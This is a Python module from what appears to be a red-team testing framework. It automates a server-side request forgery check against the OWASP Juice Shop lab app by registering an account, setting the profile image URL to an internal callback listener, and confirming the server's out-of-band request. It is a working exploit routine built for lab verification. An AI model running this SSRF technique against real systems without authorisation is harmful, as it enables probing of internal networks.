"""Server-side request forgery on Juice Shop, proven out-of-band (Y-06).

Juice Shop fetches a user-supplied profile-image URL server-side, but only for a logged-in
user. So we register a throwaway lab account, log in, then set the profile image to the lab
listener with a unique token. A hit from the Juice Shop container proves the server made the
request. The callback uses the lab-INTERNAL listener address, because the fetch happens from
inside the target, not from us. Our own `/hits` lookup goes through the host-published port.

Auth is sent both as a Bearer header and as the `token` cookie, because the profile page uses
the cookie while REST routes use the header. `IMAGE_URL_PATH` is Juice Shop's documented SSRF
endpoint; it is exercised by the lab test (`test_web_lab.py`), not asserted here.
"""

from red.adapters.http import HttpTool
from red.domains.web.juice_auth import LAB_PASSWORD, register_and_login
from red.lab import JUICE_SHOP, OOB_LISTENER, OOB_LISTENER_INTERNAL
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

IMAGE_URL_PATH = "/profile/image/url"


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="SSRF via profile image URL",
        cwe_id="CWE-918",
        stride_category="Information Disclosure",
        mitre_technique_id="T1190",
        target=url,
        severity="high",
    )


def _auth_headers(bearer: str | None) -> dict[str, str]:
    if not bearer:
        return {}
    return {"Authorization": f"Bearer {bearer}", "Cookie": f"token={bearer}"}


def run(
    http: HttpTool, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    listener_internal: str = OOB_LISTENER_INTERNAL, token: str | None = None,
) -> VerifiedFinding | None:
    """Live attempt. The target must reach `listener_internal`; we read hits via `listener`."""
    token = token or new_token()
    email = f"ssrf-{token}@horusmart.lab"
    bearer = register_and_login(http, base_url, email=email, password=LAB_PASSWORD)

    url = base_url.rstrip("/") + IMAGE_URL_PATH
    callback = f"{listener_internal.rstrip('/')}/ssrf/{token}"
    http.request("POST", url, data={"imageUrl": callback}, headers=_auth_headers(bearer))

    verdict, proof = OobCallbackOracle(
        http, token, listener=listener,
        requests=[
            {"method": "POST", "path": "/rest/user/login", "note": f"login as {email}"},
            {"method": "POST", "path": IMAGE_URL_PATH, "note": f"imageUrl={callback}"},
        ],
    ).judge()
    return keep(_candidate(url), verdict, proof)
